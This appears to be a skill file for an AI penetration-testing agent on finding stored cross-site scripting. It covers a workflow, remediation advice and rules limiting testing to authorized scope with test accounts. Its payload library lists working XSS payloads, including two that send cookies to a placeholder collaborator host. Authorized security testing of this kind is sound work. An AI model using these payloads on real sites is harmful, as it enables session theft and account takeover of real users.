---
skill: stored-xss
name: Stored Cross-Site Scripting Testing
version: 1.0.0
category: xss
severity: critical
owasp: [A03:2021]
cwe: [CWE-79]
tags: [vapt, xss, stored, persistent, client-side]
inputs: [target, endpoints, parameter, write_endpoint, read_endpoint]
outputs: [findings.json, poc/, evidence/]
---

# Stored XSS

## Purpose
Detect and confirm XSS where attacker input is persisted server-side and
later rendered to other users (or the same user) in a way that executes.

## When to Use
- Profile fields, comments, reviews, tickets, chat messages, usernames,
  bios, avatars, file names, upload metadata.
- Admin panels that render user-submitted data.
- Any endpoint that writes to a datastore and any endpoint that reads it back.
- SPA apps rendering persisted JSON in the DOM.
- Email/notification templates that include user data.

## Preconditions & Signals
- Write endpoint accepts user text and returns 200/201.
- Read endpoint renders user data in HTML or DOM.
- No server-side sanitisation on storage or render.
- Admin/other users can view the stored content.

## Agent Workflow
1. **Identify write → read pairs** — map every write endpoint and where its
   data appears (list view, detail view, admin view, email template).
2. **Baseline** — submit a unique marker, find it rendered.
3. **Context analysis** — same as Reflected XSS: tag/attribute/script/style/URL.
4. **Payload injection** — use context-specific payload from library; inject
   at write time, observe at read time.
5. **Second-session validation** — log in as a *different* user (or admin)
   and render the stored payload. Confirm execution in their browser.
6. **Persistence confirmation** — re-fetch the read endpoint after a session
   reset; payload still present.
7. **Escalation** — test admin panel rendering, email template rendering,
   PDF export, CSV export (formula injection is separate).
8. **Evidence** — write request, read response, second-user browser evidence,
   OOB callback.

## Payload Library

**Basic stored payloads**
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
```

**In profile / bio fields (attribute context)**
```
" onmouseover="alert(1)
" autofocus onfocus="alert(1)
```

**In comments / reviews (HTML body context)**
```html
<b>hi</b><img src=x onerror=alert(1)>
```

**In username (rendered in many places)**
```html
<script>alert(document.domain)</script>
"><img src=x onerror=alert(1)>
```

**In file name / upload metadata**
```
"><svg onload=alert(1)>.png
"><img src=x onerror=alert(1)>
```

**In admin panel (often less filtered)**
```html
<svg/onload=alert(1)>
<details open ontoggle=alert(1)>
```

**OOB exfil (stealthier)**
```html
<img src="https://COLLAB/?c="+document.cookie>
<script>fetch('https://COLLAB/?d='+btoa(document.cookie))</script>
```

**Markdown / rich-text bypass**
```
[click](javascript:alert(1))
![x](x" onerror="alert(1))
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Payload executes in second user's browser | Stored XSS confirmed |
| Payload persists after re-login | Persistence confirmed |
| Admin panel renders payload | Privilege-escalation XSS confirmed |
| OOB callback from victim browser | Confirmed |
| Payload stored but rendered encoded | Not XSS — defense works |

## False Positives
- Payload stored but rendered HTML-encoded.
- Payload stored in JSON rendered via `textContent`.
- CSP blocks inline script execution (still report as hardening issue if
  CSP is the only defence).
- Payload only visible to the attacker (self-view) — check with second user.

## Tooling
`Burp Suite` (Repeater + Scanner), `dalfox`, `XSStrike`, `Playwright`/
`Puppeteer` (two-session validation), `interactsh-client`, `nuclei -t xss`.

## Reporting
Write endpoint, read endpoint, parameter, payload, second-user evidence,
persistence proof, impact (admin takeover, mass account compromise,
wormable XSS), CVSS (critical).

## Remediation
- Context-aware output encoding on render.
- Allowlist sanitisation on input (DOMPurify for HTML).
- Store raw, render encoded — do not store pre-encoded.
- CSP as defence-in-depth.
- Separate admin panel rendering with stricter controls.
- Sanitise file names and metadata.

## Safety & Rules
- Authorized scope only.
- **Never** store a payload that executes against real users in production.
  Use a test account and a test content path; clean up after testing.
- For admin-panel proof, coordinate with the client's admin test account.
- Use OOB exfil with a canary token, not real session cookies.
- Clean up all stored payloads immediately after validation.
- Log every write and read request.

## References
- OWASP: "Stored Cross Site Scripting"
- CWE-79
- PortSwigger: "Stored XSS"